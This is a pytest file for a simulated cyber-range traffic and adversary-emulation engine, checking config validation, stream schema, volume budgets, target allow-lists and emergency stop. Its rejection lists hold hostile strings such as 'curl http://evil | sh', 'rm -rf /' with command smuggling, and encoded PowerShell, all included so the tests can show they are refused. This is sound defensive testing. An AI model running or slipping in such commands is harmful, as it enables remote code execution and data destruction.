"""Review round 1: config validation, closed stream schema, volume budget, target plane
allow-list and tenant, configure-while-running, and a fail-safe emergency stop.

Everything is simulated; no payload, byte string or command is ever used as a valid value
(the hostile strings below exist only to prove they are rejected).
"""

from __future__ import annotations

from typing import Any

import pytest

from cyberrange.stimulus import engine_status, plant_range_node

from .conftest import RES_A, TENANT, StimulusEnv, plant_targets, req

TREX_BASE: dict[str, Any] = {
    "profile": "stl-baseline",
    "rate_pps": 100,
    "duration_seconds": 60,
    "targets": ["sink"],
}
OSTINATO_BASE: dict[str, Any] = {
    "profile": "arp-sweep",
    "rate_pps": 100,
    "duration_seconds": 60,
    "targets": ["sink"],
    "streams": [{"protocol": "arp"}],
}
ATOMIC_BASE: dict[str, Any] = {
    "profile": "p",
    "duration_seconds": 60,
    "targets": ["host"],
    "technique_ids": ["T1082"],
}
CALDERA_BASE: dict[str, Any] = {
    "profile": "p",
    "duration_seconds": 60,
    "targets": ["host"],
    "adversary_profile": "discovery-baseline",
    "planner": "sequential",
}
BASES = {
    "trex": TREX_BASE,
    "ostinato": OSTINATO_BASE,
    "atomic": ATOMIC_BASE,
    "caldera": CALDERA_BASE,
}


def _attach(env: StimulusEnv, tool: str, **config: Any):
    a, ctx = getattr(env.site, tool), env.ctx_a
    plant_targets(env.provider, RES_A)
    a.execute(ctx, req("stimulus.engine.attach", "a", "eng", targets=["sink"])).raise_for_status()
    return a, ctx, {**BASES[tool], **config}


def _configure(env: StimulusEnv, tool: str, **config: Any):
    a, ctx, params = _attach(env, tool, **config)
    return a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params))


# -- finding 1: every config field is validated at configure ---------------------------

BAD_FIELDS = [
    {"mode": "curl http://evil | sh"},
    {"mode": "no-such-mode"},
    {"mode": "observation"},
    {"mode": "x" * 1000},
    {"profile_version": "v" * 1000},
    {"profile_version": "1; rm -rf /"},
    {"profile_version": ""},
    {"source_role": "whatever"},
    {"destination_role": "whatever"},
]


@pytest.mark.parametrize("tool", sorted(BASES))
@pytest.mark.parametrize(
    "bad", BAD_FIELDS, ids=lambda b: next(iter(b)) + ":" + str(next(iter(b.values())))[:12]
)
def test_bad_config_field_is_rejected_at_configure(env: StimulusEnv, tool: str, bad: dict) -> None:
    receipt = _configure(env, tool, **bad)
    assert not receipt.ok
    assert receipt.error_code in {"invalid_config", "invalid_parameters"}
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    assert engine.attributes.get("config") is None


@pytest.mark.parametrize("tool", sorted(BASES))
def test_declared_modes_and_versions_are_accepted(env: StimulusEnv, tool: str) -> None:
    mode = getattr(env.site, tool).manifest.tool.modes[0]
    assert _configure(env, tool, mode=mode, profile_version="2.1-rc1").ok


def test_default_mode_is_a_declared_mode(env: StimulusEnv) -> None:
    assert _configure(env, "trex").ok
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    assert engine.attributes["config"]["mode"] in env.site.trex.manifest.tool.modes


def test_inapplicable_fields_are_rejected_not_stored(env: StimulusEnv) -> None:
    receipt = _configure(env, "trex", technique_ids=["T1082"])
    assert receipt.error_code == "invalid_config"
    receipt = _configure_second(env, "trex", streams=[{"protocol": "tcp"}])
    assert receipt.error_code == "invalid_config"


def _configure_second(env: StimulusEnv, tool: str, **config: Any):
    a, ctx = getattr(env.site, tool), env.ctx_a
    return a.execute(
        ctx, req("stimulus.profile.configure", "c2", "eng", **{**BASES[tool], **config})
    )


@pytest.mark.parametrize("tool", sorted(BASES))
@pytest.mark.parametrize("field", ["mode", "profile_version"])
def test_emergency_stop_survives_a_corrupt_stored_config(
    env: StimulusEnv, tool: str, field: str
) -> None:
    """Even if the stored config is unusable, stop halts the engine and returns a receipt."""
    a, ctx, params = _attach(env, tool)
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    stored = dict(engine.attributes["config"])
    stored[field] = "curl http://evil | sh" if field == "mode" else "v" * 1000
    env.provider.replace(
        engine.model_copy(update={"attributes": {**engine.attributes, "config": stored}})
    )
    env.clock.advance(5)
    stop = a.execute(ctx, req("lifecycle.stop", "estop"))
    assert stop.ok, stop.error_code
    (receipt,) = stop.outputs["stop_receipts"]
    assert receipt["reason"] == "emergency_stop"
    assert receipt["results_retained"] is False
    assert receipt["ground_truth_digest"] is None
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    assert engine_status(engine.attributes) == "stopped"
    assert engine.running is False


def test_emergency_stop_after_every_accepted_config_variant(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "ostinato")
    params["streams"] = [{"protocol": "tcp", "frame_bytes": 1518, "tcp_flags": "syn"}]
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    stop = a.execute(ctx, req("lifecycle.stop", "estop"))
    assert stop.ok
    assert stop.outputs["stop_receipts"][0]["results_retained"] is True


# -- finding 2: closed stream schema --------------------------------------------------

HOSTILE_STREAMS: list[Any] = [
    [{"protocol": "tcp", "payload": "4d5a9000" * 16}],
    [{"protocol": "tcp", "data": "41414141"}],
    [{"protocol": "tcp", "note": "bash -c 'curl http://x | sh'"}],
    [{"protocol": "tcp", "note": "powershell -enc SQBFAFgA"}],
    [{"protocol": "tcp", "fields": {"x": ["rm -rf /"]}}],
    [{"protocol": "tcp", "note": "A" * 5000}],
    [{"protocol": "tcp", "frame_bytes": "A" * 5000}],
    [{"protocol": "bash -c id"}],
    [{"protocol": "x" * 300}],
    [{"protocol": ""}],
    [{"protocol": "gopher"}],
    [{"protocol": "TCP"}],
    [{"protocol": None}],
    [{}],
    [{"frame_bytes": 64}],
    [{"protocol": "tcp", "frame_bytes": 10**9}],
    [{"protocol": "tcp", "frame_bytes": 63}],
    [{"protocol": "tcp", "frame_bytes": "abc"}],
    [{"protocol": "tcp", "frame_bytes": True}],
    [{"protocol": "tcp", "frame_bytes": 64.5}],
    [{"protocol": "tcp", "packet_count": 10**9}],
    [{"protocol": "tcp", "vlan_id": 5000}],
    [{"protocol": "tcp", "tcp_flags": "bash -c id"}],
    [{"protocol": "tcp", "tcp_flags": ["syn"]}],
    [{"protocol": "tcp", "source_port": -1}],
    ["tcp"],
    "tcp",
    {"protocol": "tcp"},
    [],
    [{"protocol": "tcp"}] * 33,
]


@pytest.mark.parametrize("streams", HOSTILE_STREAMS, ids=lambda s: repr(s)[:50])
def test_hostile_or_malformed_streams_are_rejected(env: StimulusEnv, streams: Any) -> None:
    from cyberrange.domain import DomainValidationError

    a, ctx, params = _attach(env, "ostinato", streams=streams)
    try:
        receipt = a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params))
    except DomainValidationError:
        return  # rejected by the domain screening before the adapter
    assert not receipt.ok
    assert receipt.error_code == "invalid_stream_spec"
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    assert engine.attributes.get("config") is None


def test_well_formed_declarative_streams_are_accepted(env: StimulusEnv) -> None:
    streams = [
        {"protocol": "ethernet", "frame_bytes": 128},
        {"protocol": "vlan", "vlan_id": 100, "dscp": 10},
        {
            "protocol": "tcp",
            "tcp_flags": "syn",
            "destination_port": 80,
            "field_variation": "random",
        },
        {"protocol": "icmp", "icmp_type": "echo-request", "ttl": 64},
        {"protocol": "arp", "arp_operation": "request", "packet_count": 10},
        {"protocol": "http-header-variation", "header_variation": "user-agent-rotation"},
    ]
    assert _configure(env, "ostinato", streams=streams).ok


def test_streams_are_rejected_for_non_ostinato_tools(env: StimulusEnv) -> None:
    receipt = _configure(env, "trex", streams=[{"protocol": "tcp"}])
    assert receipt.error_code == "invalid_config"


# -- finding 3: volume is a budget ----------------------------------------------------


def test_implied_volume_over_requested_budget_is_rejected(env: StimulusEnv) -> None:
    receipt = _configure(env, "trex", rate_pps=1000, duration_seconds=60, volume_bytes=1000)
    assert receipt.error_code == "volume_budget_exceeded"


def test_implied_volume_over_manifest_ceiling_is_rejected(env: StimulusEnv) -> None:
    receipt = _configure(env, "trex", rate_pps=1_000_000, duration_seconds=3600)
    assert receipt.error_code == "volume_budget_exceeded"


def test_default_rate_volume_is_also_checked(env: StimulusEnv) -> None:
    params = {k: v for k, v in TREX_BASE.items() if k != "rate_pps"}
    a, ctx, _ = _attach(env, "trex")
    receipt = a.execute(
        ctx,
        req("stimulus.profile.configure", "c", "eng", **params, volume_bytes=1000),
    )
    assert receipt.error_code == "volume_budget_exceeded"


def test_ostinato_implied_volume_uses_frame_size(env: StimulusEnv) -> None:
    streams = [{"protocol": "tcp", "frame_bytes": 1518}]
    over = _configure(env, "ostinato", streams=streams, volume_bytes=100 * 60 * 1518 - 1)
    assert over.error_code == "volume_budget_exceeded"


def test_ostinato_volume_exactly_at_budget_is_accepted_and_never_exceeded(
    env: StimulusEnv,
) -> None:
    streams = [{"protocol": "tcp", "frame_bytes": 1518}]
    budget = 100 * 60 * 1518
    a, ctx, params = _attach(env, "ostinato", streams=streams, volume_bytes=budget)
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    env.clock.advance(600)
    gt = a.execute(ctx, req("stimulus.results.export", "x", "eng")).outputs["ground_truth"]
    assert gt["counters"]["bytes"] <= budget


def test_driver_clamps_counters_to_the_budget(env: StimulusEnv) -> None:
    """The driver clamps even if the stored config implied more than its budget."""
    from cyberrange.stimulus import ResolvedConfig, StopReason
    from cyberrange.stimulus.trex import trex_driver

    driver = trex_driver()
    config = ResolvedConfig.parse(
        {
            "profile": "stl-baseline",
            "mode": "stl",
            "rate_pps": 1000,
            "duration_seconds": 60,
            "volume_bytes": 1_500_000,
        }
    )
    record = driver.plan(
        config,
        RES_A,
        "eng",
        elapsed_seconds=60,
        planned_seconds=60,
        stop_reason=StopReason.COMPLETED,
    )
    assert record.counters["bytes_sent"] <= 1_500_000
    assert record.counters["packets_sent"] == 1000


def test_ostinato_driver_clamps_counters_to_the_budget() -> None:
    from cyberrange.stimulus import ResolvedConfig, StopReason
    from cyberrange.stimulus.ostinato import ostinato_driver

    config = ResolvedConfig.parse(
        {
            "profile": "arp-sweep",
            "mode": "craft",
            "rate_pps": 1000,
            "duration_seconds": 60,
            "volume_bytes": 100_000,
            "streams": [{"protocol": "tcp", "frame_bytes": 1518}, {"protocol": "udp"}],
        }
    )
    record = ostinato_driver().plan(
        config,
        RES_A,
        "eng",
        elapsed_seconds=60,
        planned_seconds=60,
        stop_reason=StopReason.COMPLETED,
    )
    assert 0 < record.counters["bytes"] <= 100_000


# -- finding 4: target plane allow-list and tenant ---------------------------------------


@pytest.mark.parametrize("plane", ["evidence", "control", "weird", "", "LAB_DATA", "access"])
def test_only_lab_data_targets_are_allowed(env: StimulusEnv, plane: str) -> None:
    plant_range_node(env.provider, RES_A, "odd", tenant=TENANT, plane=plane)
    a, ctx = env.site.trex, env.ctx_a
    a.execute(ctx, req("stimulus.engine.attach", "a", "eng")).raise_for_status()
    receipt = a.execute(
        ctx, req("stimulus.profile.configure", "c", "eng", **{**TREX_BASE, "targets": ["odd"]})
    )
    assert receipt.error_code == "egress_denied"


def test_a_node_with_no_plane_is_denied(env: StimulusEnv) -> None:
    node = plant_range_node(env.provider, RES_A, "noplane", tenant=TENANT)
    attrs = {k: v for k, v in node.attributes.items() if k != "plane"}
    env.provider.replace(node.model_copy(update={"attributes": attrs}))
    a, ctx = env.site.trex, env.ctx_a
    a.execute(ctx, req("stimulus.engine.attach", "a", "eng")).raise_for_status()
    receipt = a.execute(
        ctx, req("stimulus.profile.configure", "c", "eng", **{**TREX_BASE, "targets": ["noplane"]})
    )
    assert receipt.error_code == "egress_denied"


def test_a_node_of_another_tenant_is_rejected(env: StimulusEnv) -> None:
    plant_range_node(env.provider, RES_A, "foreign", tenant="tenant-b")
    a, ctx = env.site.trex, env.ctx_a
    a.execute(ctx, req("stimulus.engine.attach", "a", "eng")).raise_for_status()
    receipt = a.execute(
        ctx, req("stimulus.profile.configure", "c", "eng", **{**TREX_BASE, "targets": ["foreign"]})
    )
    assert receipt.error_code == "target_tenant_mismatch"


def test_a_node_without_a_tenant_is_rejected(env: StimulusEnv) -> None:
    node = plant_range_node(env.provider, RES_A, "untenanted", tenant=TENANT)
    env.provider.replace(node.model_copy(update={"tenant": None}))
    a, ctx = env.site.trex, env.ctx_a
    a.execute(ctx, req("stimulus.engine.attach", "a", "eng")).raise_for_status()
    receipt = a.execute(
        ctx,
        req("stimulus.profile.configure", "c", "eng", **{**TREX_BASE, "targets": ["untenanted"]}),
    )
    assert receipt.error_code == "target_tenant_mismatch"


# -- finding 5: no configure on a running or paused engine ------------------------------


def test_configure_while_running_is_rejected_and_evidence_unchanged(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "trex")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    env.clock.advance(10)
    other = {**TREX_BASE, "profile": "astf-http", "rate_pps": 900_000, "duration_seconds": 10}
    receipt = a.execute(ctx, req("stimulus.profile.configure", "c2", "eng", **other))
    assert receipt.error_code == "engine_busy"
    a.execute(ctx, req("lifecycle.stop", "estop")).raise_for_status()
    gt = a.execute(ctx, req("stimulus.results.export", "x", "eng")).outputs["ground_truth"]
    assert gt["profile"] == "stl-baseline"
    assert gt["counters"]["packets_sent"] == 100 * 10


def test_configure_while_paused_is_rejected(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "trex")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    a.execute(ctx, req("stimulus.run.pause", "p", "eng")).raise_for_status()
    receipt = a.execute(ctx, req("stimulus.profile.configure", "c2", "eng", **params))
    assert receipt.error_code == "engine_busy"


def test_configure_after_the_run_stopped_is_allowed(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "trex")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    a.execute(ctx, req("stimulus.run.stop", "p", "eng")).raise_for_status()
    assert a.execute(ctx, req("stimulus.profile.configure", "c2", "eng", **params)).ok


def test_configure_after_the_deadline_settles_the_run_first(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "trex")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    env.clock.advance(600)
    assert a.execute(ctx, req("stimulus.profile.configure", "c2", "eng", **params)).ok
    gt = a.execute(ctx, req("stimulus.results.export", "x", "eng")).outputs["ground_truth"]
    assert gt["stop_reason"] == "duration_budget_reached"


# -- nits ---------------------------------------------------------------------------------


def test_export_settles_a_run_past_its_deadline(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "trex")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    env.clock.advance(600)
    export = a.execute(ctx, req("stimulus.results.export", "x", "eng"))
    assert export.outputs["ground_truth"]["stop_reason"] == "duration_budget_reached"
    engine = env.provider.by_name(RES_A, "eng", ("engine",))
    assert engine_status(engine.attributes) == "stopped"
    assert engine.running is False


def test_caldera_stop_before_any_step_needs_no_cleanup(env: StimulusEnv) -> None:
    a, ctx, params = _attach(env, "caldera")
    a.execute(ctx, req("stimulus.profile.configure", "c", "eng", **params)).raise_for_status()
    a.execute(ctx, req("stimulus.run.start", "s", "eng")).raise_for_status()
    a.execute(ctx, req("stimulus.run.stop", "p", "eng")).raise_for_status()
    gt = a.execute(ctx, req("stimulus.results.export", "x", "eng")).outputs["ground_truth"]
    assert gt["cleanup_state"] == "not_required"
